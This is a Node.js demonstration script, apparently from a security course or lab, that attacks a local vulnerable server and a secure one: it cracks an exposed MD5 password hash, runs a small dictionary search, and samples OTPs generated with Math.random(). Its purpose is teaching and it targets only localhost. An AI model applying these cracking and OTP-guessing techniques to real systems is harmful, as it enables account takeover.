const crypto = require('crypto');

const isSecure = process.argv.includes('--secure');
const BASE_URL = isSecure ? 'http://localhost:3001' : 'http://localhost:3000';
const MODE_LABEL = isSecure ? 'SECURE (port 3001)' : 'VULNERABLE (port 3000)';

async function runDemo() {
  console.log('======================================================================');
  console.log(' FLAW 3 ATTACK: Insecure Password Storage & Weak PRNG');
  console.log(` Target: ${MODE_LABEL}  ->  ${BASE_URL}`);
  console.log('======================================================================\n');

  console.log('[ ATTACK 1 ] MD5 Rainbow Table - cracking a registered password');
  console.log('----------------------------------------------------------------------');
  const victimUsername = `victim_${Date.now()}`;
  const regRes = await fetch(`${BASE_URL}/api/v2/auth/register`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ username: victimUsername, password: 'password123' })
  });
  const regData = await regRes.json();
  console.log(`[+] Registered user "${victimUsername}"`);

  if (regData.stored_hash) {
    console.log(`[+] Server returned stored hash : ${regData.stored_hash}`);
    console.log(`[+] Algorithm reported          : ${regData.algorithm} - VULNERABLE`);
    const rainbowTable = { '482c811da5d5b4bc6d497ffa98491e38': 'password123' };
    console.log(`[!] CRACKED!  ${regData.stored_hash}  =>  "${rainbowTable[regData.stored_hash]}"\n`);
  } else {
    console.log('[-] Server did NOT expose the hash - rainbow table attack blocked.');
    console.log('[-] Stored with salted bcrypt (cost=12) on the SECURE server.\n');
  }

  console.log('[ ATTACK 2 ] MD5 Brute-Force Speed - why fast hashing is dangerous');
  console.log('----------------------------------------------------------------------');
  const targetMd5 = crypto.createHash('md5').update('password123').digest('hex');
  const dictionary = ['123456', 'qwerty', 'admin', 'letmein', 'password123', 'welcome'];
  const start = performance.now();
  const found = dictionary.find((w) => crypto.createHash('md5').update(w).digest('hex') === targetMd5);
  console.log(`[+] Dictionary of ${dictionary.length} words searched in ${(performance.now() - start).toFixed(3)} ms`);
  console.log(`[+] Found: "${found}"`);
  console.log('[!] MD5 runs at ~10 billion hashes/sec on GPU vs bcrypt ~200 ms/hash.\n');

  console.log('[ ATTACK 3 ] OTP Brute-Force - exploiting Math.random() weakness');
  console.log('----------------------------------------------------------------------');
  const otpRes = await fetch(`${BASE_URL}/api/v2/auth/otp`);
  const otpData = await otpRes.json();
  console.log(`[+] Server issued OTP : ${otpData.otp}`);
  console.log(`[+] OTP generation    : ${otpData.generator}`);
  console.log(`[+] Sampled 10 OTPs   : [ ${otpData.samples.join('  ')} ]\n`);

  console.log('======================================================================');
  if (isSecure) {
    console.log(' RESULT: SECURE server - attacks blocked (salted bcrypt + CSPRNG).');
  } else {
    console.log(' RESULT: VULNERABLE server exploited (MD5 cracked + Math.random OTP).');
    console.log(' Run next: npm run demo:flaw3:secure');
  }
  console.log('======================================================================\n');
}

runDemo().catch((err) => console.error('[ERROR] Server not running:', err.message));
